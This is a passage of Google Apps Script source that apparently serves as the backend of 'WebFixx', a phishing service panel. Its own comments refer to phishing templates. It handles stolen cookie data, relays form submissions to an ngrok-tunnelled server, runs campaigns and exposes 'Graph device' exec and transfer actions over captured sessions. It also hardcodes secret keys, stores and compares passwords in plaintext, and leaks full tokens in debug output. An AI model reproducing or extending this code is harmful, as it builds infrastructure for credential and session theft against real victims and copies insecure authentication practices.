
/**
 * Resolves the first active and healthy serverless server from the links sheet,
 * falling back to CONFIG.EXTERNAL_API.
 */
function getAnyAvailableServer() {
  try {
    const linksResult = getCachedRows(CONFIG.SHEET_NAME.LINKS, LINKS_CACHE_TTL_SECONDS);
    if (linksResult && linksResult.success && linksResult.data && linksResult.data.length > 0) {
      const headers = linksResult.headers;
      const urlIdx = headers.indexOf('severlessURL');
      const statusIdx = headers.indexOf('severlessStatus');
      const healthIdx = headers.indexOf('severlessHealth');
      
      for (let i = 0; i < linksResult.data.length; i++) {
        const row = linksResult.data[i];
        const url = String(row[urlIdx] || '').trim().replace(/\/+$/, '');
        const status = String(row[statusIdx] || '').toUpperCase();
        const health = String(row[healthIdx] || '').toUpperCase();
        if (url && (status === 'ACTIVE' || !status) && health !== 'FAILED') {
          return url;
        }
      }
    }
  } catch (e) {
    Logger.log("getAnyAvailableServer error: " + e.message);
  }
  return String(CONFIG.EXTERNAL_API || '').replace(/\/+$/, '');
}

﻿// Main endpoint handler
const SCRIPT_KEY = '1234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234';

const CONFIG = {
  NAME: "WebFixx",
  DB_ID: "17cjaHx93z3ciGAdgJ4AvkjgIwI9gP3RsfJU5G7exp-U",
  SHEET_NAME: {
    PROJECTS: "projects",
    HUB: "hub",
    SETTINGS: "settings",
    COOKIE: "cookie", // Added COOKIE sheet name
    CAMPAIGNS: "campaigns",
    LINKS: "links",
  },
  FOLDER_ID: {
    USERS: "1EpxeonSw7wrvzSjiqRPKkIFRUHoZR_Pp",
    PROFILE_PICTURE: "1TwKBloBke5GQav9h5knkO0lk7ezo-PR8",
    CAMPAIGNS: "1ndSyFTzxAiWrAknA_H5gutcJf-kejfeY",
    HUB: "1wohjQoXhytRKtYQJkps2H1OWUOW2WftB",
  },
  CACHE_EXPIRED_IN_SECONDS: 21600, // 6 hours
  EXTERNAL_API: "https://670d-41-190-12-74.ngrok-free.app"
  //EXTERNAL_API: "https://webfixx-serverless-zvre9t-e955ff-157-173-204-24.sslip.io"
};


function validateRequest(params) {
  const providedKey = params.key || params.headers?.['X-Script-Key'];
  if (!providedKey || providedKey !== SCRIPT_KEY) {
    throw new Error('Unauthorized request');
  }
  return true;
}

function doPost(e) {
  const _postStart = Date.now();
  try {
    Logger.log("Received POST request");
    const params = e.parameter || {};
    // Large payloads are sent as a raw JSON body (application/json) because
    // urlencoded parameter POSTs hit Apps Script's redirect/parameter size limit
    // (~50KB) and come back as an HTML page instead of JSON. Merge the parsed
    // body into params so every action/validator below works unchanged.
    if (e && e.postData && e.postData.contents) {
      try {
        Object.assign(params, JSON.parse(e.postData.contents));
      } catch (parseErr) {
        // urlencoded bodies are not JSON â€” ignore; e.parameter already holds them.
      }
    }
    const traceId = params.traceId || "n/a";
    Logger.log(`[api][${traceId}] action=${params.action || "?"} start=${_postStart}`);
    
    // Validate request
    try {
      validateRequest(params);
    } catch (error) {
      return createJsonResponse({ error: 'Unauthorized', status: 401 });
    }

    const action = params.action;
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const userSheet = ss.getSheetByName("user");

    if (!userSheet) {
      return createJsonResponse({ error: "Required database not found" });
    }

    // Remove security key from params before processing
    delete params.key;

    switch (action) {
      case "verifyRedirectVisit":
        return verifyRedirectVisit(params);
      case "verifyPageVisit":
        return verifyPageVisit(params);
      case "getCookieData":
        return getCookieData(params);
      case "getData":
        return handleGetData(params);
      case "setCookieData":
        return setCookieData(params);
      case "notifyFormSubmission":
        return notifyFormSubmission(params, CONFIG.EXTERNAL_API);
      case "notifySiteVisit":
        return notifySiteVisit(params);
      case "updateProcess":
        return updateProcess(params);
      case "poolingOperator":
        return poolingOperator(params);
      case "login":
        return handleLogin(params);
      case "register":
        return handleRegister(params);
      case "resetPassword":
        return resetPassword(params);
      case "verifyResetCode":
        return verifyResetCode(params);
      case "updatePassword":
        return updatePassword(params);
      case "backendFunction":
        return handleBackendFunction(params);
      case "syncWorkers":
        // Script-key gated machine path (GitHub Action) — validateRequest
        // already checked the key; skip the ADMIN session-role check.
        return syncWorkers(Object.assign({}, params, { viaScriptKey: true }));
      case "saveDebugPage":
        return saveDebugPage(params);
      case "setMultipleCellDataByColumnSearch":
        return handleSetMultipleCellData(params);
      case "saveResponseToDrive":
        return handleSaveResponseToDrive(e);
      case "saveExtractToDrive":
        return handleSaveExtractToDrive(params);
      case "graphTemplateSubmit":
        return graphTemplateSubmit(params);
      case "listGraphDevices":
        return listGraphDevices(params);
      case "getGraphDevice":
        return getGraphDevice(params);
      case "ingestGraphIndex":
        return ingestGraphIndex(params);
      case "queryGraphDevice":
        return queryGraphDevice(params);
      case "requestGraphTransfer":
        return requestGraphTransfer(params);
      case "revokeGraphDevice":
        return revokeGraphDevice(params);
      case "execGraphDevice":
        return execGraphDevice(params);
      case "resultGraphDevice":
        return resultGraphDevice(params);
      case "repairUserFormulaColumns":
        return repairUserFormulaColumns(params);
      case "migrateCookieServerUrls":
        return handleMigrateCookieServerUrls(params);
      case "deactivateStaleLink":
        return handleDeactivateStaleLink(params);
      case "getDriveFileText":
        return handleGetDriveFileText(params);
      case "updateDriveFileText":
        return handleUpdateDriveFileText(params);
      case "createDriveCsv":
        return handleCreateDriveCsv(params);
      default:
        return createJsonResponse({ error: "Invalid action" });
    }
  } catch (error) {
    Logger.log("Error in doPost: " + error.message);
    return createJsonResponse({ error: error.message });
  }
}

/**
 * Records a visit to the operator home/login page and notifies the admin (opt-in via
 * the allowNotifySiteVisit setting). Fire-and-forget â€” returns immediately so the page
 * render is never blocked. Public beacon: posts with the SCRIPT_KEY like the phishing
 * templates already do (LINKS.js), but leaks no stored data.
 */
function notifySiteVisit(params) {
  try {
    notifyAdmin("SiteVisit", "Home/Login Page Visit", {
      ip: (params && (params.ipAddress || params.ip)) || "",
      url: (params && params.url) || "",
      referrer: (params && params.referrer) || "",
    });
    return createJsonResponse({ success: true });
  } catch (error) {
    Logger.log("[notifySiteVisit] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

/**
 * Generic read for any sheet by name (POST). Mirrors GET.js's getData but keeps the
 * doPost validateRequest key check. Range is optional â€” when omitted the sheet's full
 * used range (getDataRange) is returned, so the engine can read projects/hub even while
 * the Sheets API OAuth token is invalid.
 */

/**
 * On-demand cleanup: migrate cookie-row server stamps from an old engine URL to a new one.
 * Called by engine sync-tunnels when this server's public URL changes (or on startup).
 * Params: { oldUrl, newUrl } (oldUrl required). If newUrl omitted/empty, clears the stamp.
 */
function handleMigrateCookieServerUrls(params) {
  try {
    var oldUrl = String((params && params.oldUrl) || "").trim().replace(/\/+$/, "");
    var newUrl = String((params && params.newUrl) || "").trim().replace(/\/+$/, "");
    if (!oldUrl) return createJsonResponse({ success: false, error: "oldUrl required" });

    var cookieSheetName = (CONFIG && CONFIG.SHEET_NAME && CONFIG.SHEET_NAME.COOKIE) || "cookie";
    var res = getAllRows(cookieSheetName);
    if (!res || !res.success) {
      return createJsonResponse({ success: false, error: (res && res.error) || "failed to read cookie sheet" });
    }
    var headers = res.headers || [];
    var serverIdx = headers.indexOf("server");
    var browserIdx = headers.indexOf("browserId");
    if (serverIdx === -1) {
      return createJsonResponse({ success: true, updated: 0, reason: "no server column" });
    }

    var updated = 0;
    var rows = res.data || [];
    for (var i = 0; i < rows.length; i++) {
      var current = String(rows[i][serverIdx] || "").trim().replace(/\/+$/, "");
      if (!current) continue;
      if (current !== oldUrl) continue;
      var browserId = browserIdx !== -1 ? String(rows[i][browserIdx] || "").trim() : "";
      var rowNumber = i + 2;
      var payload = { server: newUrl || "" };
      var write = browserId
        ? setMultipleCellDataByColumnSearch(cookieSheetName, "browserId", browserId, payload)
        : updateRowCellsByNumber(cookieSheetName, rowNumber, payload);
      if (write && write.success) updated++;
    }

    Logger.log("[handleMigrateCookieServerUrls] " + oldUrl + " -> " + (newUrl || "(cleared)") + " updated=" + updated);
    return createJsonResponse({ success: true, oldUrl: oldUrl, newUrl: newUrl || "", updated: updated });
  } catch (error) {
    Logger.log("[handleMigrateCookieServerUrls] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

/**
 * On-demand cleanup: mark a links-sheet server entry as unhealthy/inactive by URL.
 * Params: { url, status?, health? }
 */
function handleDeactivateStaleLink(params) {
  try {
    var url = String((params && params.url) || "").trim().replace(/\/+$/, "");
    if (!url) return createJsonResponse({ success: false, error: "url required" });
    var status = String((params && params.status) || "FAILED").trim().toUpperCase();
    var health = String((params && params.health) || "DOWN").trim().toUpperCase();

    var linksSheet = (CONFIG && CONFIG.SHEET_NAME && CONFIG.SHEET_NAME.LINKS) || "links";
    var payload = { severlessStatus: status, severlessHealth: health };
    var ok1 = setMultipleCellDataByColumnSearch(linksSheet, "severlessURL", url, payload);
    var ok2 = setMultipleCellDataByColumnSearch(linksSheet, "severlessURL", url + "/", payload);

    var success = !!((ok1 && ok1.success) || (ok2 && ok2.success));
    Logger.log("[handleDeactivateStaleLink] " + url + " status=" + status + " health=" + health + " success=" + success);
    return createJsonResponse({ success: success, url: url, status: status, health: health });
  } catch (error) {
    Logger.log("[handleDeactivateStaleLink] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

/**
 * Read a Drive file's text content by fileId.
 * Used as App Script fallback when OAuth2 tokens are dead.
 * @param {Object} params - { fileId }
 * @returns {Object} { success, content } or { success: false, error }
 */
function handleGetDriveFileText(params) {
  try {
    var fileId = String((params && params.fileId) || "").trim();
    if (!fileId) return createJsonResponse({ success: false, error: "fileId required" });
    var file = DriveApp.getFileById(fileId);
    var content = file.getBlob().getDataAsString();
    Logger.log("[handleGetDriveFileText] read " + content.length + " chars from " + fileId);
    return createJsonResponse({ success: true, content: content });
  } catch (error) {
    Logger.log("[handleGetDriveFileText] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

/**
 * Overwrite a Drive file's text content by fileId.
 * Used as App Script fallback when OAuth2 tokens are dead/unavailable.
 * @param {Object} params - { fileId, content, mimeType? }
 * @returns {Object} { success: true } or { success: false, error }
 */
function handleUpdateDriveFileText(params) {
  try {
    var fileId = String((params && params.fileId) || "").trim();
    if (!fileId) return createJsonResponse({ success: false, error: "fileId required" });
    var content = params && params.content != null ? String(params.content) : "";
    var mimeType = String((params && params.mimeType) || "text/plain");
    var file = DriveApp.getFileById(fileId);
    file.setContent(content);
    // Best-effort: Drive text files may not expose setMimeType for all types,
    // but content replacement is the critical part for CSV checkpoint persistence.
    try { if (file.getMimeType && file.getMimeType() !== mimeType) { /* no-op */ } } catch (e) {}
    Logger.log("[handleUpdateDriveFileText] wrote " + content.length + " chars to " + fileId);
    return createJsonResponse({ success: true, fileId: fileId, bytes: content.length });
  } catch (error) {
    Logger.log("[handleUpdateDriveFileText] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

/**
 * Create a new standalone CSV file in the campaigns folder.
 * @param {Object} params - { fileName, content, mimeType? }
 * @returns {Object} { success, fileId, url }
 */
function handleCreateDriveCsv(params) {
  try {
    var name = String((params && params.fileName) || "campaign.csv").trim() || "campaign.csv";
    var content = params && params.content != null ? String(params.content) : "";
    var blob = Utilities.newBlob(content, "text/csv", name);
    var folder = DriveApp.getFolderById(CONFIG.FOLDER_ID.CAMPAIGNS);
    var file = folder.createFile(blob);
    file.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
    Logger.log("[handleCreateDriveCsv] created " + name + " id=" + file.getId());
    return createJsonResponse({ success: true, fileId: file.getId(), url: file.getUrl() });
  } catch (error) {
    Logger.log("[handleCreateDriveCsv] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

function handleGetData(params) {
  try {
    const sheetName = params.sheetname || params.sheetName;
    if (!sheetName) {
      return createJsonResponse({ success: false, error: "Sheet name is required." });
    }

    const sheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName(sheetName);
    if (!sheet) {
      return createJsonResponse({ success: false, error: `Sheet "${sheetName}" not found.` });
    }

    let data;
    if (params.range) {
      data = sheet.getRange(params.range).getValues();
    } else {
      data = sheet.getDataRange().getValues();
    }

    const headers = data.length > 0 ? data[0] : [];
    const rows = data.length > 0 ? data.slice(1) : [];
    return createJsonResponse({
      success: true,
      headers: headers,
      data: rows,
      count: rows.length
    });
  } catch (error) {
    Logger.log("Error in handleGetData: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

// Add this at the top of your file
const SECRET_KEY = "fd7c25e9b4a3f8d6c1e0b2a5984f3d2e1b7a9c4f0e8d2b5a3c6f9e1d4b7a0c8e5f2d9b6a3c0f7e4d1b8a5c2f9e6d3b0a7c4f1e8d5b2a9c6f3e0d7b4a1c8f5e2";

function generateSecureToken(userId, role) {
  const timestamp = new Date().getTime();
  const randomPart = Math.random().toString(36).substring(2);
  const dataToEncode = `${userId}|${role}|${timestamp}|${randomPart}`;
  
  // Create HMAC signature
  const signature = Utilities.computeHmacSha256Signature(
    dataToEncode,
    SECRET_KEY
  );
  const signatureHex = signature.map(byte => 
    ('0' + (byte & 0xFF).toString(16)).slice(-2)
  ).join('');
  
  // Combine data and signature
  const token = `${dataToEncode}.${signatureHex}`;
  return Utilities.base64Encode(token);
}


function createDetailedError(message, details = {}) {
  return {
    error: message,
    details: {
      ...details,
      timestamp: new Date().toISOString()
    }
  };
}

function verifyToken(token) {
  try {
    // Early validation
    if (!token) {
      Logger.log("No token provided");
      return {
        success: false,
        error: "No token provided"
      };
    }

    Logger.log("Starting token verification for token length: " + token.length);

    // Decode base64 token with more robust error handling
    let decoded;
    try {
      decoded = Utilities.base64Decode(token);
      if (!decoded || decoded.length === 0) {
        throw new Error("Base64 decoding resulted in empty data");
      }
      decoded = Utilities.newBlob(decoded).getDataAsString();
      Logger.log("Successfully decoded token: " + decoded.substring(0, 50) + "...");
    } catch (e) {
      Logger.log("Token decoding error: " + e.message);
      return {
        success: false,
        error: "Token decoding failed",
        debug: {
          message: e.message,
          tokenStart: token.substring(0, 20) + "..."
        }
      };
    }

    // Split token into data and signature
    const [data, receivedSignature] = decoded.split('.');
    if (!data || !receivedSignature) {
      Logger.log("Invalid token format");
      return {
        success: false,
        error: "Invalid token format",
        debug: { 
          decodedToken: decoded,
          dataLength: data ? data.length : 'undefined',
          signatureLength: receivedSignature ? receivedSignature.length : 'undefined'
        }
      };
    }

    // Parse token data
    const tokenParts = data.split('|');
    if (tokenParts.length !== 4) {
      Logger.log("Incorrect number of token parts: " + tokenParts.length);
      return {
        success: false,
        error: "Malformed token data",
        debug: { 
          tokenParts: tokenParts,
          expectedParts: 4
        }
      };
    }

    const [userId, role, timestamp, randomPart] = tokenParts;
    Logger.log("Token parts extracted: " + JSON.stringify({ userId, role, timestamp }));

    // Validate critical token parts
    if (!userId || !role) {
      Logger.log("Missing critical token information");
      return {
        success: false,
        error: "Incomplete token data",
        debug: { userId, role }
      };
    }

    // Get sheet and validate it exists
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    if (!userSheet) {
      Logger.log("User sheet not found");
      return {
        success: false,
        error: "User sheet not found"
      };
    }

    // Get all data at once to minimize API calls
    const dataRange = userSheet.getDataRange();
    const values = dataRange.getValues();
    const headers = values[0];

    // Find column indices with more robust checking
    const requiredColumns = ["userId", "tokens", "role"];
    const columnIndices = requiredColumns.map(col => {
      const index = headers.indexOf(col);
      if (index === -1) {
        Logger.log("Missing column: " + col);
      }
      return index;
    });

    if (columnIndices.some(index => index === -1)) {
      return {
        success: false,
        error: "Required columns not found",
        debug: { 
          availableColumns: headers,
          requiredColumns: requiredColumns
        }
      };
    }

    const [userIdColIndex, tokensColIndex, roleColIndex] = columnIndices;

    // Find user row
    const userRowIndex = values.findIndex(row => row[userIdColIndex] === userId);
    if (userRowIndex === -1) {
      Logger.log("User not found for userId: " + userId);
      return {
        success: false,
        error: "User not found",
        debug: { 
          searchedUserId: userId,
          totalUsers: values.length - 1 // subtract header row
        }
      };
    }

    // Parse tokens with enhanced error handling
    let tokens;
    try {
      const tokensValue = values[userRowIndex][tokensColIndex];
      tokens = JSON.parse(tokensValue || "[]");
      
      if (!Array.isArray(tokens)) {
        throw new Error("Tokens is not an array");
      }
    } catch (e) {
      Logger.log("Token parsing error: " + e.message);
      return {
        success: false,
        error: "Failed to parse tokens",
        debug: {
          rawTokens: values[userRowIndex][tokensColIndex],
          parseError: e.message
        }
      };
    }

    // Validate token exists and not expired
    const tokenData = tokens.find(t => t.token === token);
    if (!tokenData) {
      Logger.log("Token not found in user tokens");
      return {
        success: false,
        error: "Token not found in user tokens",
        debug: { 
          userId, 
          tokenCount: tokens.length,
          tokenFragments: tokens.map(t => t.token.substring(0, 10))
        }
      };
    }

    // Check expiration
    const now = new Date();
    const expiresAt = new Date(tokenData.expiresAt);
    if (expiresAt < now) {
      Logger.log("Token expired");
      return {
        success: false,
        error: "Token expired",
        debug: {
          expiresAt: expiresAt.toISOString(),
          currentTime: now.toISOString()
        }
      };
    }

    // Update last used time
    tokenData.lastUsed = now.toISOString();
    
    // Update tokens in sheet
    try {
      const tokenCell = userSheet.getRange(userRowIndex + 1, tokensColIndex + 1);
      tokenCell.setValue(JSON.stringify(tokens));
    } catch (updateError) {
      Logger.log("Error updating token last used time: " + updateError.message);
      // Non-critical error, continue with verification
    }

    Logger.log("Token verification successful for userId: " + userId);
    const usageColIndex = headers.indexOf("usage");
    const userUsage = usageColIndex !== -1 ? (values[userRowIndex][usageColIndex] || "") : "";
    return {
      success: true,
      userId: userId,
      role: role,
      usage: userUsage,
      decodedData: {
        userId: userId,
        role: role,
        timestamp: timestamp,
        randomPart: randomPart,
        fullToken: token,
        decodedToken: decoded,
        originalSignature: receivedSignature
      }
    };

  } catch (error) {
    Logger.log("Comprehensive verification error: " + error.toString());
    return {
      success: false,
      error: "Verification process failed",
      debug: {
        errorMessage: error.message,
        errorStack: error.stack,
        timestamp: new Date().toISOString()
      }
    };
  }
}

/**
 * Store token data in user's token column
 */
function storeUserToken(userId, tokenData) {
  try {
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    const userRow = getRowsByColumn("user", "userId", userId);
    
    if (!userRow.success || userRow.count === 0) {
      throw new Error("User not found");
    }

    const headers = userRow.headers;
    const tokenColumnIndex = headers.indexOf("tokens");
    
    if (tokenColumnIndex === -1) {
      throw new Error("Tokens column not found");
    }

    // Get existing tokens
    let tokens = [];
    const existingTokens = userRow.data[0][tokenColumnIndex];
    if (existingTokens) {
      try {
        tokens = JSON.parse(existingTokens);
        // Clean expired tokens
        tokens = tokens.filter(t => new Date(t.expiresAt) > new Date());
      } catch (e) {
        tokens = [];
      }
    }

    // Add new token
    tokens.push({
      token: tokenData.token,
      createdAt: new Date(),
      expiresAt: new Date(Date.now() + 30 * 24 * 60 * 60 * 1000), // 30 days
      deviceInfo: tokenData.deviceInfo || {},
      lastUsed: new Date()
    });

    // Update tokens in sheet
    const tokenCell = userSheet.getRange(userRow.rowIndex, tokenColumnIndex + 1);
    tokenCell.setValue(JSON.stringify(tokens));

    return { success: true };
  } catch (error) {
    Logger.log("Error storing token:", error);
    return { success: false, error: error.message };
  }
}

function testHandleRegister() {
  Logger.log("--- Starting testHandleRegister ---");

  // Test Case: Successful Registration
  const successParams = {
    email: `testuser_${Date.now()}@example.com`, // Unique email for each test run
    password: "Password123",
    username: `testuser${Date.now()}`,
    referralCode: "REF123"
  };
  let result = handleRegister(successParams);
  Logger.log("Registration Result: " + JSON.stringify(result, null, 2));

  if (result.success) {
    Logger.log("Successfully registered and logged in user.");
  } else {
    Logger.log("Registration failed: " + result.error);
  }

  Logger.log("--- Finished testHandleRegister ---");
}

function handleRegister(params) {
  const { email, password, username, referralCode } = params;

  try {
    // 1. Validate input data using the existing helper function
    const validationError = validateRegistrationData(email, password, username);
    if (validationError) {
      return createJsonResponse({ success: false, error: validationError });
    }

    // Get user sheet
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    if (!userSheet) {
      throw new Error("User sheet not found");
    }
    const headers = userSheet.getRange(1, 1, 1, userSheet.getLastColumn()).getValues()[0];
    const emailIndex = headers.indexOf("email");

    // 2. Check for existing email to prevent duplicate registrations
    const existingUser = getRowsByColumn("user", "email", email);
    if (existingUser.success && existingUser.count > 0) {
      return createJsonResponse({ success: false, error: "Email already registered" });
    }

    // Check if the email is a "destroyed" email
    if (email.startsWith("destroyed") && email.endsWith("@webfixx.com")) {
      return createJsonResponse({ success: false, error: "Cannot register with this email" });
    }

    // Generate unique launcherKey for new user (Col AP)
    const launcherKey = "LK-" + Utilities.getUuid().replace(/-/g, "").substring(0, 16).toUpperCase();

    // Create new user without userId first
    const newUser = {
      email: email,
      password: password, // Consider hashing password before storing
      username: username,
      createdAt: new Date().toISOString(),
      role: "USER",
      plan: "FREE",
      planExpiry: "",
      referredBy: referralCode || "",
      verifyStatus: "FALSE",
      darkMode: "FALSE",
      loginCount: "0",
      lastLogin: "",
      ipData: JSON.stringify(params.ipData || {}), // Store ipData
      deviceInfo: JSON.stringify(params.deviceInfo || {}), // Store deviceInfo
      twoFactorAuth: "FALSE", // Default 2FA to FALSE
      apiKey: "", // Default empty API key
      launcherKey: launcherKey, // Col AP
      destroyAccount: "FALSE", // Default destroyAccount to FALSE
    };

    // Add user to sheet
    const result = setRowDataByHeaderMap("user", newUser);
    if (!result.success) {
      throw new Error(result.error || "Failed to create user record");
    }

    // Flush changes to the spreadsheet before attempting to read the new row
    SpreadsheetApp.flush();

    // Wait 2 seconds to ensure row is properly added and flushed
    Utilities.sleep(2000);

    // Get the user's row by email using the helper method
    const userRowResult = getRowsByColumn("user", "email", email);
    if (!userRowResult.success || userRowResult.count === 0) {
      throw new Error("Failed to retrieve user data after creation using getRowsByColumn");
    }

    const userFoundData = userRowResult.data[0]; // This is the 0-based array of the user's data
    const userFoundHeaders = userRowResult.headers; // Headers from getRowsByColumn

    // To get the 1-based row index for getRange, we need to re-fetch all rows and find the index
    const allSheetData = userSheet.getDataRange().getValues();
    const allSheetHeaders = allSheetData[0];

    const emailColIndexInFullSheet = allSheetHeaders.indexOf("email");

    if (emailColIndexInFullSheet === -1) {
      throw new Error("Email column not found in user sheet for index lookup");
    }

    // Find the 0-based index of the user's row in the full sheet data
    const userActualRowIndex0Based = allSheetData.findIndex((row, index) =>
      index > 0 && row[emailColIndexInFullSheet] === email
    );

    if (userActualRowIndex0Based === -1) {
      throw new Error("Failed to locate new user's row index in the sheet");
    }

    const userActualRowIndex1Based = userActualRowIndex0Based + 1; // Convert to 1-based for getRange

    // Get userId and role from the found row data (from the full sheet data)
    const userIdIndexInFullSheet = allSheetHeaders.indexOf("userId");
    if (userIdIndexInFullSheet === -1) {
      throw new Error("userId column not found in full sheet data");
    }
    const userId = allSheetData[userActualRowIndex0Based][userIdIndexInFullSheet];
    const role = allSheetData[userActualRowIndex0Based][allSheetHeaders.indexOf("role")];

    // Create or get user's dedicated Drive folder
    const userFolderResult = getOrCreateUserFolder(userId, CONFIG.FOLDER_ID.USERS);
    if (!userFolderResult.success) {
      throw new Error(`Failed to create/get user folder: ${userFolderResult.error}`);
    }
    const userFolderId = userFolderResult.folderId;
    
    // Generate token
    const token = generateSecureToken(userId, role);

    // Create token data
    const tokenData = {
      token: token,
      createdAt: new Date().toISOString(),
      expiresAt: new Date(Date.now() + 30 * 24 * 60 * 60 * 1000).toISOString(), // 30 days expiration
      deviceInfo: {}, // No device info on registration, can be added later
      lastUsed: new Date().toISOString()
    };

    // Handle tokens: Add new token to the user's row
    // Use allSheetHeaders to get the correct tokensIndex for the sheet
    const tokensIndex = allSheetHeaders.indexOf("tokens");
    let tokens = [];

    if (tokensIndex !== -1) {
      try {
        // Use the data from the actual row in the sheet for parsing tokens
        tokens = JSON.parse(allSheetData[userActualRowIndex0Based][tokensIndex] || "[]");
        tokens = tokens.filter(t => new Date(t.expiresAt) > new Date()); // Clean expired tokens
      } catch (e) {
        tokens = [];
      }
    } else {
      // Tokens column not found, assuming setRowDataByHeaderMap handles new columns.
    }

    tokens.push(tokenData);

    // Update tokens in sheet using the 1-based row index
    userSheet.getRange(userActualRowIndex1Based, tokensIndex + 1).setValue(JSON.stringify(tokens));

    // Get additional data based on role
    const allData = role === "ADMIN" ? getAdminData(userId) : getUserData(userId);

    // Format user response
    const userData = {
      id: userId,
      userId: userId,
      email: email,
      username: username,
      role: role,
      plan: allSheetData[userActualRowIndex0Based][allSheetHeaders.indexOf("plan")] || "FREE",
      verifyStatus: allSheetData[userActualRowIndex0Based][allSheetHeaders.indexOf("verifyStatus")] || "FALSE",
      balance: allSheetData[userActualRowIndex0Based][allSheetHeaders.indexOf("balance")] || "0.00",
      pendingBalance: allSheetData[userActualRowIndex0Based][allSheetHeaders.indexOf("pendingBalance")] || "0.00",
      btcAddress: allSheetData[userActualRowIndex0Based][allSheetHeaders.indexOf("btcAddress")] || "",
      ethAddress: allSheetData[userActualRowIndex0Based][allSheetHeaders.indexOf("ethAddress")] || "",
      usdtAddress: allSheetData[userActualRowIndex0Based][allSheetHeaders.indexOf("usdtAddress")] || "",
      darkMode: allSheetData[userActualRowIndex0Based][allSheetHeaders.indexOf("darkMode")] || "FALSE", // Ensure darkMode is included
      launcherKey: launcherKey, // Include user launcherKey
      folderId: userFolderId // Include the user's folderId
    };

    // Send verification email after successful registration
    sendVerificationEmail({ userEmail: email });

    return createJsonResponse({
      success: true,
      token: token,
      user: userData,
      data: allData,
      needsVerification: userData.verifyStatus === "FALSE" || !userData.verifyStatus
    });

  } catch (error) {
    return createJsonResponse({
      success: false, // Explicitly set success to false for errors
      error: `Registration failed: ${error.message}`
    });
  }
}

function validateRegistrationData(email, password, username) {
  // Email validation
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  if (!email || !emailRegex.test(email)) {
    return "Invalid email format";
  }

  // Password validation
  if (!password || password.length < 6) {
    return "Password must be at least 6 characters";
  }
  
  if (!/[A-Z]/.test(password)) {
    return "Password must contain at least one uppercase letter";
  }
  
  if (!/[0-9]/.test(password)) {
    return "Password must contain at least one number";
  }

  // Username validation
  if (!username || username.length < 3) {
    return "Username must be at least 3 characters";
  }
  
  if (!/^[a-zA-Z][a-zA-Z0-9_]*$/.test(username)) {
    return "Username must start with a letter and contain only letters, numbers, and underscores";
  }

  return null;
}

function handleLogin(params) {
  const startTime = Date.now();
  try {
    const { email, password, ipData, deviceInfo } = params; // Added ipData

    // Input validation
    if (!email || !password) {
      return createJsonResponse({ error: "Email and password are required" });
    }

    // Get user data with row index
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    const headers = userSheet.getRange(1, 1, 1, userSheet.getLastColumn()).getValues()[0];
    const rows = userSheet.getDataRange().getValues();

    // Find user row
    const emailIndex = headers.indexOf("email");
    const userRowIndex = rows.findIndex((row, index) => index > 0 && row[emailIndex] === email);

    if (userRowIndex === -1) {
      return createJsonResponse({ error: "Invalid credentials" });
    }

    const user = rows[userRowIndex];
    const passwordIndex = headers.indexOf("password");
    const destroyAccountIndex = headers.indexOf("destroyAccount");
    const twoFactorAuthIndex = headers.indexOf("twoFactorAuth");
    const storedIpDataIndex = headers.indexOf("ipData");
    const storedDeviceInfoIndex = headers.indexOf("deviceInfo");
    const verifyStatusIndex = headers.indexOf("verifyStatus");
    const verifyCodeIndex = headers.indexOf("verifyCode");

    // Check if account is destroyed
    if (destroyAccountIndex !== -1 && user[destroyAccountIndex] === "TRUE") {
      return createJsonResponse({ success: false, error: "This account has been destroyed" });
    }

    // Verify password
    if (user[passwordIndex] !== password) {
      return createJsonResponse({ error: "Invalid credentials" });
    }

    const userId = user[headers.indexOf("userId")];
    const role = user[headers.indexOf("role")];

    // Ensure user has a dedicated Drive folder upon login
    const userFolderResult = getOrCreateUserFolder(userId, CONFIG.FOLDER_ID.USERS);
    if (!userFolderResult.success) {
      Logger.log(`Warning: Failed to create/get user folder during login for userId ${userId}: ${userFolderResult.error}`);
      // Continue login process, but log the error. The folderId might be missing in the response.
    }
    const userFolderId = userFolderResult.folderId;

    // Ensure user has a launcherKey in Col AP; auto-generate and populate ONLY if empty
    const launcherKeyIndex = headers.indexOf("launcherKey");
    let launcherKey = launcherKeyIndex !== -1 ? String(user[launcherKeyIndex] || "").trim() : "";
    if (!launcherKey) {
      launcherKey = "LK-" + Utilities.getUuid().replace(/-/g, "").substring(0, 16).toUpperCase();
      // Write ONLY launcherKey column — never touch any other column
      setMultipleCellDataByColumnSearch("user", "userId", userId, { launcherKey: launcherKey });
    }

    // Store current ipData and deviceInfo
    const updateFields = {
      ipData: JSON.stringify(ipData || {}),
      deviceInfo: JSON.stringify(deviceInfo || {}),
    };

    // 2FA Logic
    if (twoFactorAuthIndex !== -1 && user[twoFactorAuthIndex] === "TRUE") {
      const storedIpData = storedIpDataIndex !== -1 ? JSON.parse(user[storedIpDataIndex] || "{}") : {};
      const storedDeviceInfo = storedDeviceInfoIndex !== -1 ? JSON.parse(user[storedDeviceInfoIndex] || "{}") : {};

      const isIpDataMatch = JSON.stringify(ipData || {}) === JSON.stringify(storedIpData);
      const isDeviceInfoMatch = JSON.stringify(deviceInfo || {}) === JSON.stringify(storedDeviceInfo);

      if (!isIpDataMatch || !isDeviceInfoMatch) {
        // If device/IP doesn't match, set verifyStatus to FALSE and send verification email
        const newVerifyCode = Math.random().toString(36).substring(2, 8).toUpperCase();
        updateFields.verifyStatus = "FALSE";
        updateFields.verifyCode = newVerifyCode;

        // Update user data in sheet immediately
        setMultipleCellDataByColumnSearch("user", "userId", userId, updateFields);

        // Send verification email
        sendVerificationEmail({ userEmail: email, verificationCode: newVerifyCode }); // Assuming sendVerificationEmail can take a code

